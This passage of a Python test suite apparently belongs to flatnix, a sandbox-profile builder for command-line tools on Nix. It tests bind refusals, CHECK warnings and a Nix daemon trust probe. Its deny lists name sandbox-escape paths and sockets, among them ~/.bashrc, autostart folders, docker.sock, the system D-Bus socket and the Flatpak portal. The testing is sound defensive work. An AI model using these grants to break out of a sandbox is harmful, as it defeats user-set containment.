        kf = K.KeyFile(text)
        self.assertEqual(kf.to_text(), text)
        kf.set("Desktop Entry", "X-Flatpak", "org.x.Foo")
        kf.remove("Desktop Entry", "Name")
        out = kf.to_text()
        self.assertIn("X-Flatpak=org.x.Foo\n\n[Desktop Action x]", out)
        self.assertNotIn("Name[de]", out)

    def test_exec_quoting(self):
        argv = K.parse_exec('foo "a b" \'c d\' "x\\"y" %U # comment')
        self.assertEqual(argv, ["foo", "a b", "c d", 'x"y', "%U"])
        self.assertEqual(K.join_exec(["/p/foo", "a b", "$HOME", "%U"]), '/p/foo "a b" "\\$HOME" %U')
        self.assertEqual(K.parse_exec(K.join_exec(["a b", 'q"`$\\'])), ["a b", 'q"`$\\'])
        self.assertEqual(K.escape("a\\b"), "a\\\\b")
        self.assertEqual(K.unescape("a\\\\b\\s"), "a\\b ")


class CliWrapper(unittest.TestCase):
    """flatnix-mkprofile wrap-cli (docs/cli-sandbox.md 6.4): the profile is
    the empty base context plus the entry's options; nothing names a tool."""

    STORE = "/nix/store/" + "0" * 32

    def spec(self, **kw):
        s = {"name": "t", "cli": {}}
        s.update(kw)
        return s

    def test_layers_from_options_only(self):
        layers, perms, extra = WC.build_permissions(self.spec())
        self.assertEqual(layers, ["cli"])
        ctx = perms["context"]
        self.assertEqual(
            (ctx["shared"], ctx["sockets"], ctx["devices"], ctx["filesystems"]), ([], [], [], [])
        )
        self.assertEqual(extra, [])
        layers, perms, _ = WC.build_permissions(
            self.spec(
                network=True,
                allowSshAgent=True,
                permissions=["--socket=wayland"],
                env={"A": "1", "B": None},
            ),
        )
        self.assertEqual(layers, ["cli", "cli:network", "cli:allowSshAgent", "cli:permissions"])
        self.assertEqual(perms["context"]["shared"], ["network"])
        self.assertEqual(sorted(perms["context"]["sockets"]), ["ssh-auth", "wayland"])
        self.assertEqual(perms["environment"], {"A": "1", "B": None})
        with self.assertRaises(W.BuildError):
            WC.build_permissions(self.spec(permissions=["--filesystem=xdg-run/.flatpak"]))

    def test_runtime_detection_is_generic(self):
        # the kind comes from the engine signatures of what the entry's
        # programs exec (engine.py), never from package or program names
        host = frozenset({G.SUID_HOST, G.SUID_API})
        for sigs, kind in ((host | {G.ELECTRON_SWITCH}, "electron"), (host, "chromium")):
            hit = D.Hit("/nix/store/x/libexec/x", frozenset(), True, [], None, sigs, True)
            scanner = EngineSignals.Scanner([hit])
            self.assertEqual(WC.inner_sandbox_kind(["/nix/store/w/bin/app"], [], scanner), kind)
        self.assertIsNone(WC.inner_sandbox_kind([], [], EngineSignals.Scanner([])))
        self.assertIsNone(
            WC.inner_sandbox_kind(["/nix/store/w/bin/app"], [], EngineSignals.Scanner([]))
        )
        layers, perms, _ = WC.build_permissions(self.spec(), "electron")
        self.assertIn("cli:electron", layers)
        self.assertEqual(perms["environment"]["ELECTRON_DISABLE_SANDBOX"], "1")
        layers, perms, _ = WC.build_permissions(self.spec(allowUserNamespaces=True), "electron")
        self.assertNotIn("cli:electron", layers)
        _, _, extra = WC.build_permissions(self.spec(), "chromium")
        self.assertEqual(extra, ["--no-sandbox"])

    def test_names_and_paths(self):
        for bad in ("", "a b", "-x", "a/b", "x" * 65):
            with self.assertRaises(W.BuildError):
                WC.plan(self.spec(name=bad, shell=self.STORE + "-bash/bin/bash"), {})
        self.assertIsNone(WC.PROGRAM_RE.match(".hidden"))
        self.assertIsNone(WC.PROGRAM_RE.match("a/b"))

    def full_spec(self, **cli):
        sh = self.STORE + "-bash"
        spec = {
            "name": "t",
            "shell": sh + "/bin/bash",
            "cli": cli,
            "fhs": {"binSh": sh + "/bin/sh", "usrBinEnv": sh + "/bin/env"},
            "profileDefaults": {
                "hostClosures": {},
                "seccomp": {"filtersDir": sh},
                "tools": {},
                "flatpakInfo": {},
            },
            "launcher": sh + "/bin/flatnix-run",
            "wrapperShell": sh + "/bin/sh",
        }
        return spec, {sh: []}

    def test_landlock_and_host_theming(self):
        # Landlock IPC scoping follows security.flatnix.landlock (auto when
        # unset); host theming is never on in a cli sandbox (no host home).
        opts = WC.plan(*self.full_spec())["profile"]["options"]
        self.assertEqual((opts["landlock"], opts["hostTheming"]), ("auto", False))
        spec, closures = self.full_spec()
        spec["profileDefaults"]["options"] = {"landlock": "off"}
        opts = WC.plan(spec, closures)["profile"]["options"]
        self.assertEqual((opts["landlock"], opts["hostTheming"]), ("off", False))

    def test_landlock_per_entry(self):
        # cli.<name>.landlock (the module resolves null to the global
        # value): "require" lands in the profile; anything else than
        # auto/require/off is refused at build time
        spec, closures = self.full_spec()
        spec["profileDefaults"]["options"] = {"landlock": "require"}
        self.assertEqual(WC.plan(spec, closures)["profile"]["options"]["landlock"], "require")
        spec["profileDefaults"]["options"] = {"landlock": "yes"}
        with self.assertRaises(W.BuildError):
            WC.plan(spec, closures)

    def test_network_mode(self):
        # cli.<name>.networkMode (docs/cli-sandbox.md 5.7): a private mode
        # with the network is options.network, as apps.<name>.network;
        # "host" or null is the host's namespace (no option); a mode
        # without the network, an unknown one, or one without pasta is
        # refused at build time
        pasta = self.STORE + "-passt/bin/pasta"
        for mode in ("no-loopback", "no-lan"):
            spec, closures = self.full_spec()
            spec.update(network=True, networkMode=mode)
            spec["profileDefaults"]["tools"] = {"pasta": pasta}
            r = WC.plan(spec, closures)
            self.assertEqual(r["profile"]["options"]["network"], mode)
            self.assertIn("networkMode=" + mode, r["manifest"]["grants"])
            # no landlock CHECK: the namespace has no host abstract socket
            self.assertEqual(
                [
                    c
                    for c in WC.report_checks(spec | {"options": {"landlock": "off"}})
                    if "landlock" in c
                ],
                [],
            )
        for mode in (None, "host"):
            spec, closures = self.full_spec()
            spec.update(network=True, networkMode=mode)
            self.assertNotIn("network", WC.plan(spec, closures)["profile"]["options"])
        spec, closures = self.full_spec()
        spec.update(network=True, networkMode="no-lan")
        with self.assertRaisesRegex(W.BuildError, "pasta"):
            WC.plan(spec, closures)
        spec["profileDefaults"]["tools"] = {"pasta": pasta}
        spec["networkMode"] = "private"
        with self.assertRaisesRegex(W.BuildError, "networkMode"):
            WC.plan(spec, closures)
        spec.update(network=False, networkMode="no-lan")
        with self.assertRaisesRegex(W.BuildError, "needs network"):
            WC.plan(spec, closures)

    def test_bind_source_above_runtime_dir(self):
        # a bind of the runtime directory or a directory above it (/run,
        # /run/user, any spelling) shows every host socket there and
        # flatnix's own state: refused at build time, as the GUI refuses
        # the same paths as filesystems; /nix likewise (Nix's state, the
        # daemon socket)
        for src in (
            "/run",
            "/run/user",
            "/run/user/1000",
            "/var/run",
            "/var/run/user",
            "//run/user",
            "/run/./user",
            "/run/user/1000/.flatpak",
            "/nix",
            "/nix/",
        ):
            spec, closures = self.full_spec(binds=[{"src": src, "dest": "/hostrun"}])
            with self.assertRaises(W.BuildError, msg=src):
                WC.plan(spec, closures)
        for src in ("/run/media", "/srv/run/user", "/runx", "/nix/store", "/nixos"):
            spec, closures = self.full_spec(binds=[{"src": src, "dest": "/x"}])
            WC.plan(spec, closures)

    def test_report_checks(self):
        # the cli report's CHECKs come from the GUI report's generic
        # classifiers (context.py, Plan.userns_identity_grants), never
        # from the tool
        def checks(**kw):
            cli = {"binds": kw.pop("binds", [])}
            return WC.report_checks(self.spec(cli=cli, **kw))

        def one(prefix, **kw):
            got = [c for c in checks(**kw) if c.startswith(prefix)]
            self.assertEqual(len(got), 1, (prefix, kw, checks(**kw)))
            return got[0]

        self.assertEqual(checks(), [])
        self.assertEqual(checks(network=True, permissions=["--socket=wayland"]), [])
        # read-write binds into the home directory, whatever readOnly says
        for src in ("~/x", "/home/alice/x", "/root/x"):
            for extra in ({}, {"readOnly": ["hooks"]}):
                c = one("CHECK: writable home path", binds=[{"src": src, "mode": "rw", **extra}])
                self.assertIn(f"bind {src} rw", c)
                self.assertIn("runs code the tool wrote", c)
        for b in ({"src": "~/x", "mode": "ro"}, {"src": "/srv/data", "mode": "rw"}):
            self.assertEqual(checks(binds=[b]), [], b)
        # a writable home grant in permissions, likewise
        self.assertIn(
            "~/.config/foo",
            one("CHECK: writable home path", permissions=["--filesystem=~/.config/foo"]),
        )
        # host-escape grants (context.py ESCAPE_BUS_NAMES, ESCAPE_SOCKETS,
        # escape_filesystem_reason)
        for perm, shown in (
            ("--talk-name=org.freedesktop.Flatpak", "org.freedesktop.Flatpak=talk"),
            ("--talk-name=org.gnome.Shell.Extensions", "org.gnome.Shell.Extensions=talk"),
            ("--socket=session-bus", "session-bus"),
            ("--filesystem=~/.config/autostart", "~/.config/autostart"),
        ):
            c = one("CHECK: host-escape grant", permissions=[perm])
            self.assertIn(shown, c)
            self.assertIn("outside the sandbox", c)
        # an escape is not listed again as a writable home path, and is
        # listed once in the escape line
        self.assertFalse(
            any(
                c.startswith("CHECK: writable home path")
                for c in checks(permissions=["--filesystem=~/.local/bin"])
            )
        )
        c = one("CHECK: host-escape grant", permissions=["--filesystem=~/.local/bin"])
        self.assertEqual(c.count("~/.local/bin"), 1, c)
        c = one(
            "CHECK: host-escape grant",
            binds=[{"src": "/run/user/1000/docker.sock", "mode": "ro"}],
        )
        self.assertIn("bind /run/user/1000/docker.sock ro", c)
        # runtime-directory grants, read-only ones too
        for perm in ("--filesystem=xdg-run/pipewire-0", "--filesystem=/run/user/1000/foo:ro"):
            c = one("CHECK: runtime-directory grant", permissions=[perm])
            self.assertIn(perm.split("=", 1)[1], c)
        self.assertIn(
            "bind /run/user/1000/foo ro",
            one("CHECK: runtime-directory grant", binds=[{"src": "/run/user/1000/foo"}]),
        )
        # user namespaces with a socket of a service that identifies its
        # clients by /.flatpak-info (Plan.userns_identity_grants)
        self.assertEqual(checks(allowUserNamespaces=True), [])
        self.assertEqual(checks(permissions=["--socket=pulseaudio"]), [])
        c = one(
            "CHECK: user namespaces with",
            allowUserNamespaces=True,
            permissions=["--socket=pulseaudio", "--socket=wayland"],
        )
        self.assertIn("pulseaudio", c)
        self.assertIn("wayland", c)
        self.assertIn("/.flatpak-info", c)
        self.assertIn(
            "xdg-run/pipewire-0",
            one(
                "CHECK: user namespaces with",
                allowUserNamespaces=True,
                permissions=["--filesystem=xdg-run/pipewire-0"],
            ),
        )
        # bind sources count for the identity check too
        self.assertIn(
            "/run/user/1000/pulse",
            one(
                "CHECK: user namespaces with",
                allowUserNamespaces=True,
                binds=[{"src": "/run/user/1000/pulse"}],
            ),
        )
        # a read-write bind that is a host escape is not listed again as a
        # writable home path
        got = checks(binds=[{"src": "~/.bashrc", "mode": "rw"}])
        self.assertIn(
            "bind ~/.bashrc rw",
            one("CHECK: host-escape grant", binds=[{"src": "~/.bashrc", "mode": "rw"}]),
        )
        self.assertFalse(any(c.startswith("CHECK: writable home path") for c in got), got)
        # absolute spellings of a home directory, in permissions and binds:
        # the same CHECKs as the ~/ spelling
        for perm, prefix in (
            ("--filesystem=/home/me/.config/autostart", "CHECK: host-escape grant"),
            ("--filesystem=/home/me/.config/systemd/user:create", "CHECK: host-escape grant"),
            ("--filesystem=/root/.bashrc", "CHECK: host-escape grant"),
            ("--filesystem=/home/me/x", "CHECK: writable home path"),
            ("--filesystem=/root//x", "CHECK: writable home path"),
            ("--filesystem=/home", "CHECK: writable home path"),
        ):
            got = checks(permissions=[perm])
            self.assertEqual(len(got), 1, (perm, got))
            self.assertTrue(got[0].startswith(prefix), (perm, got))
        for perm in ("--filesystem=/home/me/x:ro", "--filesystem=/homes/x", "--filesystem=/rootfs"):
            self.assertEqual(checks(permissions=[perm]), [], perm)
        for src in (
            "/home/me/.config/autostart",
            "/var/home/me/.config/autostart",
            "~/.config/./autostart",
        ):
            got = checks(binds=[{"src": src, "mode": "rw"}])
            self.assertEqual(len(got), 1, got)
            self.assertTrue(got[0].startswith("CHECK: host-escape grant"), got)
        # an engine's name in the path counts in any mode
        one("CHECK: host-escape grant", binds=[{"src": "/home/docker/.bashrc", "mode": "ro"}])
        one("CHECK: host-escape grant", permissions=["--filesystem=/home/podman/podman.sock:ro"])
        with self.assertRaises(W.BuildError):
            checks(permissions=["--filesystem=xdg-run/.flatpak"])

    def test_report_checks_from_merged_grants(self):
        # the ssh-agent and "landlock = off with the network" CHECKs follow
        # the grants the profile gets, from the options or from
        # `permissions`, and not the options alone
        def checks(**kw):
            return WC.report_checks(self.spec(**kw))

        def ssh(**kw):
            return [c for c in checks(**kw) if c.startswith("CHECK: ssh-agent")]

        def off(**kw):
            return [
                c for c in checks(**kw) if c.startswith("CHECK: landlock = off with the network")
            ]

        self.assertEqual(len(ssh(allowSshAgent=True)), 1)
        self.assertEqual(len(ssh(permissions=["--socket=ssh-auth"])), 1)
        self.assertEqual(len(ssh(allowSshAgent=True, permissions=["--socket=ssh-auth"])), 1)
        self.assertEqual(ssh(allowSshAgent=True, permissions=["--nosocket=ssh-auth"]), [])
        self.assertEqual(ssh(), [])
        self.assertIn("sign", ssh(allowSshAgent=True)[0])
        landlock_off = {"options": {"landlock": "off"}}
        self.assertEqual(len(off(network=True, **landlock_off)), 1)
        self.assertEqual(len(off(permissions=["--share=network"], **landlock_off)), 1)
        self.assertEqual(off(network=True, permissions=["--unshare=network"], **landlock_off), [])
        self.assertEqual(off(**landlock_off), [])
        for ll in ("auto", "require"):
            self.assertEqual(off(network=True, options={"landlock": ll}), [], ll)
        self.assertEqual(off(network=True), [])
        self.assertIn("X server", off(network=True, **landlock_off)[0])

    def test_bind_source_refused_like_extra_binds(self):
        # the extraBinds source rules (shared-lists.json systemSecrets) apply
        # to cli binds as well: the raw system bus, systemd's sockets, Flatpak's
        # state, /proc, Nix's state and the raw X11 sockets, at, under or
        # above them; the whole home and ~/.var (other sandboxes' data)
        for src in (
            "/",
            "~/",
            "~/.var",
            "~/.var/app/org.example.Other",
            "~/.var/cli/other",
            "/run/dbus",
            "/run/dbus/system_bus_socket",
            "/var/run/dbus",
            "/run/systemd",
            "/run/systemd/private",
            "/run/flatpak",
            "/proc",
            "/proc/1/root",
            "/nix/var",
            "/nix/var/nix/daemon-socket/socket",
            "/tmp",
            "/tmp/.X11-unix",
            "/tmp/.X11-unix/X0",
            "//tmp/.X11-unix",
        ):
            spec, closures = self.full_spec(binds=[{"src": src, "dest": "/x"}])
            with self.assertRaises(W.BuildError, msg=src):
                WC.plan(spec, closures)
        for src in ("/tmp/work", "/srv/proc", "/nix/store", "~/.varx", "~/x", "/run/media"):
            spec, closures = self.full_spec(binds=[{"src": src, "dest": "/x"}])
            WC.plan(spec, closures)
        # a bind without a source is a build error, not a crash
        spec, closures = self.full_spec(binds=[{"dest": "/x"}])
        with self.assertRaises(W.BuildError):
            WC.plan(spec, closures)

    def test_bind_destinations(self):
        """A `dest` that the launcher refuses is refused at build time. The
        launcher's test reads the same file (user_binds in cli.rs)."""

        def refusal(**bind):
            try:
                WC.plan(*self.full_spec(binds=[{"src": "/srv/src", **bind}]))
            except W.BuildError as e:
                return str(e)
            return None

        with open(BIND_DESTINATIONS) as f:
            table = json.load(f)
        for verdict in ("refused", "accepted"):
            for row in table[verdict]:
                dest, mode = row["dest"], row.get("mode", "ro")
                if mode == "dev" or dest.startswith("$XDG_RUNTIME_DIR/"):
                    continue
                with self.subTest(row):
                    got = refusal(dest=dest, mode=mode)
                    want = row.get("cli", verdict)
                    self.assertEqual("refused" if got else "accepted", want, got)
                    if got:
                        self.assertIn(f"cli.t.binds: destination {dest} is ", got)
        # without a dest the source is the place, and the message says so
        self.assertEqual(
            "cli.t.binds: /usr/share/x cannot have the same path in the sandbox, which is"
            " reserved (flatnix sets it up itself). Set dest to another path",
            refusal(src="/usr/share/x"),
        )
        # the tool starts without an optional source, such as a device that is
        # not plugged in, so only the launcher refuses those
        self.assertIsNone(refusal(src="/dev/ttyUSB0", optional=True))
        self.assertIsNone(refusal(dest="/usr", optional=True))
        self.assertIsNone(refusal(src="/usr/share/x", dest="/srv/x"))
        self.assertIsNone(refusal(src="~/x"))

    def test_cli_report(self):
        # flatnix-mkprofile cli-report: the eval-time grants of each entry,
        # then its CHECKs, in report.txt and report.json
        entries = [
            {
                "name": "a",
                "appId": "org.flatnix.cli.a",
                "package": "a-1",
                "grants": ["network", "home ~/.var/cli/a"],
                "spec": {"name": "a", "permissions": ["--talk-name=org.freedesktop.Flatpak"]},
            },
            {
                "name": "b",
                "appId": "org.flatnix.cli.b",
                "package": "(shell only)",
                "grants": ["home ~/.var/cli/b"],
                "spec": {"name": "b", "cli": {"binds": [{"src": "~/x", "mode": "rw"}]}},
            },
            {
                "name": "c",
                "appId": "org.flatnix.cli.c",
                "package": "c-1",
                "grants": ["home ~/.var/cli/c"],
                "spec": {"name": "c"},
            },
        ]
        txt, js = WC.cli_report(entries)
        lines = txt.splitlines()
        self.assertEqual(len(lines), 3)
        self.assertTrue(
            lines[0].startswith(
                "org.flatnix.cli.a  a-1  network, home ~/.var/cli/a, CHECK: host-escape"
            ),
            lines[0],
        )
        self.assertIn("CHECK: writable home path", lines[1])
        self.assertEqual(lines[2], "org.flatnix.cli.c  c-1  home ~/.var/cli/c")
        self.assertEqual(js["schemaVersion"], 1)
        self.assertEqual(
            [(e["name"], e["appId"], e["package"]) for e in js["cli"]],
            [
                ("a", "org.flatnix.cli.a", "a-1"),
                ("b", "org.flatnix.cli.b", "(shell only)"),
                ("c", "org.flatnix.cli.c", "c-1"),
            ],
        )
        self.assertEqual(js["cli"][2]["grants"], ["home ~/.var/cli/c"])
        self.assertTrue(js["cli"][0]["grants"][2].startswith("CHECK: host-escape"))
        # the builder: $out/report.{txt,json} and the `txt` output
        from flatnix_mkprofile import cli as M

        with tempfile.TemporaryDirectory() as d:
            attrs = os.path.join(d, "attrs.json")
            outs = {"out": os.path.join(d, "out"), "txt": os.path.join(d, "report.txt")}
            with open(attrs, "w") as f:
                json.dump({"flatnix": {"entries": entries}, "outputs": outs}, f)
            with mock.patch.dict(os.environ, {"NIX_ATTRS_JSON_FILE": attrs}):
                self.assertEqual(M.main(["cli-report"]), 0)
            with open(os.path.join(outs["out"], "report.txt")) as f:
                self.assertEqual(f.read(), txt)
            with open(outs["txt"]) as f:
                self.assertEqual(f.read(), txt)
            with open(os.path.join(outs["out"], "report.json")) as f:
                self.assertEqual(json.load(f), js)

    def test_io_uring(self):
        # docs/security-tradeoffs.md 1.5: options.ioUring from the module
        # (global or the entry's value); absent for "allow"
        opts = WC.plan(*self.full_spec())["profile"]["options"]
        self.assertNotIn("ioUring", opts)
        for val, want in (("allow", None), ("deny", "deny")):
            spec, closures = self.full_spec()
            spec["profileDefaults"]["options"] = {"ioUring": val}
            opts = WC.plan(spec, closures)["profile"]["options"]
            self.assertEqual(opts.get("ioUring"), want, val)
        spec, closures = self.full_spec()
        spec["profileDefaults"]["options"] = {"ioUring": "off"}
        with self.assertRaises(W.BuildError):
            WC.plan(spec, closures)

    def test_project_options_are_generic(self):
        # no per-tool knowledge (docs/cli-sandbox.md 2): no tool's
        # configuration files or layout in the builder (no git
        # configuration, no repository layout). The one exception, the
        # default of protectHostExecuted, is a Nix default
        # (lib/cli-host-executed.nix) that reaches the builder as data.
        cli = WC.plan(*self.full_spec())["profile"]["cli"]
        self.assertEqual(
            cli["project"],
            {
                "mode": "cwd",
                "path": None,
                "rootMarkers": [],
                "readOnly": [],
                "readOnlyIfPresent": [],
            },
        )
        self.assertNotIn("git", json.dumps(cli).lower())
        self.assertEqual(cli["binds"], [])
        cli = WC.plan(
            *self.full_spec(projectRootMarkers=["flake.nix", ".hg"], projectReadOnly=[".envrc"])
        )["profile"]["cli"]
        self.assertEqual(cli["project"]["rootMarkers"], ["flake.nix", ".hg"])
        self.assertEqual(cli["project"]["readOnly"], [".envrc"])
        cli = WC.plan(*self.full_spec(protectHostExecuted=[".hg/hgrc", "a/b"]))["profile"]["cli"]
        self.assertEqual(cli["project"]["readOnlyIfPresent"], [".hg/hgrc", "a/b"])
        for bad in ("/abs", "a/../b", "a//b", "."):
            for opt in ("projectReadOnly", "protectHostExecuted"):
                with self.assertRaises(W.BuildError):
                    WC.plan(*self.full_spec(**{opt: [bad]}))
        cli = WC.plan(*self.full_spec(projectDir="/srv/p"))["profile"]["cli"]
        self.assertEqual((cli["project"]["mode"], cli["project"]["path"]), ("path", "/srv/p"))
        for bad in ("", ".", "..", "a/b"):
            with self.assertRaises(W.BuildError):
                WC.plan(*self.full_spec(projectRootMarkers=[bad]))
        for bad in ("cwd-git-root", "rel/path"):
            with self.assertRaises(W.BuildError):
                WC.plan(*self.full_spec(projectDir=bad))

    def test_bind_read_only(self):
        # binds.*.readOnly (docs/cli-sandbox.md 5.5): paths below a
        # read-write bind, as the user lists them; no default
        b = {"src": "~/.config/tool", "mode": "rw"}
        cli = WC.plan(*self.full_spec(binds=[b]))["profile"]["cli"]
        self.assertEqual(
            cli["binds"],
            [{"src": "~/.config/tool", "mode": "rw", "optional": False, "create": False}],
        )
        cli = WC.plan(*self.full_spec(binds=[dict(b, readOnly=["hooks", "a/settings.json"])]))
        self.assertEqual(
            cli["profile"]["cli"]["binds"][0]["readOnly"], ["hooks", "a/settings.json"]
        )
        for bad in ("/abs", "a/../b", "", "."):
            with self.assertRaises(W.BuildError):
                WC.plan(*self.full_spec(binds=[dict(b, readOnly=[bad])]))
        with self.assertRaises(W.BuildError):
            WC.plan(*self.full_spec(binds=[dict(b, mode="ro", readOnly=["hooks"])]))


class NixDaemonTrust(unittest.TestCase):
    """allowNixDaemon (docs/cli-sandbox.md 5.9): the launcher starts an
    untrusted proxy (`nix daemon --force-untrusted`) when the entry's Nix
    passes the build-time probe; `nixDaemonTrust = "inherit"` or a Nix
    without the feature keep the direct socket."""

    NIX = "/nix/store/" + "1" * 32 + "-nix-2.35.6/bin/nix"

    @staticmethod
    def reply(minor=38, version=b"2.35.6", trust=2):
        import struct

        out = struct.pack("<QQ", 0x6478696F, (1 << 8) | minor)
        if minor >= 33:
            out += struct.pack("<Q", len(version)) + version + b"\0" * (-len(version) % 8)
        if minor >= 35:
            out += struct.pack("<Q", trust)
        return out + struct.pack("<Q", 0x616C7473)

    def plan_cli(self, probe_result=True, **cli):
        calls = []

        def probe(nix):
            calls.append(nix)
            return probe_result, "probe said so"

        spec, graph = CliWrapper().full_spec(**cli)
        res = WC.plan(spec, graph, nix_probe=probe)
        return res["profile"]["cli"], calls

    def test_proxy_when_the_probe_passes(self):
        cli, calls = self.plan_cli(True, allowNixDaemon=True, nixDaemonNix=self.NIX)
        self.assertEqual(calls, [self.NIX])
        self.assertEqual(cli["nixDaemonTrust"], "untrusted")
        self.assertEqual(cli["nixDaemonProxy"], self.NIX)

    def test_direct_socket_when_the_probe_fails(self):
        cli, calls = self.plan_cli(False, allowNixDaemon=True, nixDaemonNix=self.NIX)
        self.assertEqual(calls, [self.NIX])
        self.assertEqual(cli["nixDaemonTrust"], "untrusted")
        self.assertNotIn("nixDaemonProxy", cli)

    def test_inherit_and_no_daemon_never_probe(self):
        cli, calls = self.plan_cli(
            True, allowNixDaemon=True, nixDaemonNix=self.NIX, nixDaemonTrust="inherit"
        )
        self.assertEqual((calls, cli["nixDaemonTrust"]), ([], "inherit"))
        self.assertNotIn("nixDaemonProxy", cli)
        cli, calls = self.plan_cli(True, nixDaemonNix=self.NIX)
        self.assertEqual(calls, [])
        self.assertNotIn("nixDaemonProxy", cli)
        self.assertNotIn("nixDaemonTrust", cli)
        # without a Nix package (lib.wrapCli without nixPackage)
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            cli, calls = self.plan_cli(True, allowNixDaemon=True)
        self.assertEqual(calls, [])
        self.assertNotIn("nixDaemonProxy", cli)
        # the build log says why the sandbox gets the direct socket
        self.assertIn("no Nix package", out.getvalue())
        self.assertIn("daemon socket directly", out.getvalue())
        with self.assertRaises(W.BuildError):
            self.plan_cli(True, allowNixDaemon=True, nixDaemonTrust="trusted")

    def test_parse_hello(self):
        self.assertEqual(WC.parse_hello(self.reply(trust=2)), ("2.35.6", 2))
        self.assertEqual(WC.parse_hello(self.reply(trust=1)), ("2.35.6", 1))
        self.assertEqual(WC.parse_hello(self.reply(minor=34)), ("2.35.6", 0))
        for bad in (b"", b"\0" * 16, self.reply()[:20], self.reply(trust=5)):
            with self.assertRaises(ValueError):
                WC.parse_hello(bad)

    def fake_nix(self, d, reply, code=0, then=""):
        p = os.path.join(d, "nix")
        with open(p, "w") as f:
            f.write(
                f"#!{sys.executable} -I\n"
                "import os, signal, sys, time\n"
                "sys.stdin.buffer.read(32)\n"
                "open(sys.argv[0] + '.args', 'w').write(repr(sys.argv[1:]))\n"
                "open(sys.argv[0] + '.env', 'w').write(repr(dict(os.environ)))\n"
                f"sys.stdout.buffer.write({reply!r})\n"
                "sys.stdout.buffer.flush()\n"
                f"{then}\n"
                f"sys.exit({code})\n"
            )
        os.chmod(p, 0o755)
        return p

    def test_probe_runs_the_handshake_against_nix(self):
        with tempfile.TemporaryDirectory() as d:
            nix = self.fake_nix(d, self.reply(trust=2))
            ok, why = WC.probe_force_untrusted(nix)
            self.assertTrue(ok, why)
            with open(nix + ".args") as f:
                args = f.read()
            for a in ("daemon-trust-override", "'--stdio'", "'--force-untrusted'", "dummy://"):
                self.assertIn(a, args)
            # no configuration of the user's
            with open(nix + ".env") as f:
                env = eval(f.read())
            self.assertEqual(env.get("NIX_USER_CONF_FILES"), "")
            self.assertNotIn("NIX_CONFIG", env)
            # a daemon that trusts us anyway, garbage, or a refusal
            for reply, code in ((self.reply(trust=1), 0), (b"error", 1), (b"", 1)):
                ok, why = WC.probe_force_untrusted(self.fake_nix(d, reply, code))
                self.assertFalse(ok, (reply, why))

    def test_a_probe_that_hangs_or_crashes_fails_the_build(self):
        # Only a Nix that refuses the command (an exit status) means the
        # feature is missing. A probe that hangs (a loaded builder) or dies
        # of a signal says nothing about the feature: the build fails
        # rather than store the direct socket for good.
        with tempfile.TemporaryDirectory() as d:
            hang = self.fake_nix(d, b"", then="time.sleep(60)")
            with self.assertRaisesRegex(W.BuildError, "did not answer"):
                WC.probe_force_untrusted(hang, timeout=0.5)
            crash = self.fake_nix(d, b"", then="os.kill(os.getpid(), signal.SIGSEGV)")
            with self.assertRaisesRegex(W.BuildError, "signal"):
                WC.probe_force_untrusted(crash)
            # a Nix that cannot run on the build machine (a cross build,
            # a missing or foreign binary) says nothing about the feature
            with self.assertRaisesRegex(W.BuildError, "cannot run"):
                WC.probe_force_untrusted(os.path.join(d, "nonexistent", "nix"))
            # the error never suggests the root-equivalent direct socket
            try:
                WC.probe_force_untrusted(os.path.join(d, "nonexistent", "nix"))
            except W.BuildError as e:
                self.assertNotIn("inherit", str(e))
            foreign = os.path.join(d, "foreign")
            with open(foreign, "wb") as f:
                f.write(b"\x7fELF\x02\x01\x01" + b"\0" * 57)
            os.chmod(foreign, 0o755)
            with self.assertRaisesRegex(W.BuildError, "cannot run"):
                WC.probe_force_untrusted(foreign)
            # through the planner as well: no profile, the error
            with self.assertRaises(W.BuildError):
                spec, graph = CliWrapper().full_spec(allowNixDaemon=True, nixDaemonNix=crash)
                WC.plan(spec, graph)


def _elf64(rodata=b"", other=b"", dynsym=None, interp=None):
    """A minimal little-endian ELF64 image with section headers: [null,
    .shstrtab, .rodata, .data] and, with `dynsym` ([(name, defined, bind)],
    bind 1 global, 2 weak), [.dynstr, .dynsym] after them; `rodata` and
    `other` are section contents. With `interp`, one PT_INTERP program
    header naming it (a dynamically linked program) after the section
    headers."""
    import struct

    shstr = b"\0.shstrtab\0.rodata\0.data\0.dynstr\0.dynsym\0"
    dynstr, syms = b"\0", struct.pack("<IBBHQQ", 0, 0, 0, 0, 0, 0)
    for name, defined, bind in dynsym or ():
        syms += struct.pack("<IBBHQQ", len(dynstr), bind << 4 | 2, 0, 3 if defined else 0, 0, 0)
        dynstr += name.encode() + b"\0"
    if dynsym is None:
        dynstr = syms = b""
    body = shstr + rodata + other + dynstr + syms
    off_shstr, off_ro = 64, 64 + len(shstr)
    off_other = off_ro + len(rodata)
    off_dynstr = off_other + len(other)
    off_syms = off_dynstr + len(dynstr)
    shoff = 64 + len(body)
    shnum = 4 if dynsym is None else 6
    hdr = b"\x7fELF" + bytes([2, 1, 1]) + b"\0" * 9
    hdr += struct.pack("<HHIQQQIHHHHHH", 3, 62, 1, 0, 0, shoff, 0, 64, 0, 0, 64, shnum, 1)

    def sh(name, typ, off, size, link=0, entsize=0):
        return struct.pack("<IIQQQQIIQQ", name, typ, 0, 0, off, size, link, 0, 1, entsize)

    shdrs = (
        sh(0, 0, 0, 0)
        + sh(1, 3, off_shstr, len(shstr))
        + sh(11, 1, off_ro, len(rodata))
        + sh(19, 1, off_other, len(other))
    )
    if dynsym is not None:
        shdrs += sh(25, 3, off_dynstr, len(dynstr)) + sh(33, 11, off_syms, len(syms), 4, 24)
    if interp is None:
        return hdr + body + shdrs
    phoff = shoff + len(shdrs)
    path = interp.encode() + b"\0"
    ph = struct.pack("<IIQQQQQQ", 3, 4, phoff + 56, 0, 0, len(path), len(path), 1)
    hdr = (
        hdr[:0x20]
        + struct.pack("<Q", phoff)
        + hdr[0x28:0x36]
        + struct.pack("<HH", 56, 1)
        + hdr[0x3A:]
    )
    return hdr + body + shdrs + ph + path


class DesktopComponentSignals(unittest.TestCase):
    def test_bus_names(self):
        for n in (
            "org.freedesktop.Notifications",
            "org.kde.StatusNotifierWatcher",
            "org.freedesktop.ScreenSaver",
            "org.a11y.Bus",
            "org.freedesktop.impl.portal.desktop.gtk",
        ):
            self.assertTrue(D.bus_name_is_session_infrastructure(n), n)
        for n in (
            "org.freedesktop.secrets",  # password managers own it sandboxed
            "org.kde.StatusNotifierItem-1-1",
            "org.freedesktop.portal.Desktop",
            "org.freedesktop.NotificationsX",
            "",
            None,
        ):
            self.assertFalse(D.bus_name_is_session_infrastructure(n), n)

    def test_unit_binding(self):
        self.assertEqual(
            D.unit_session_binding(
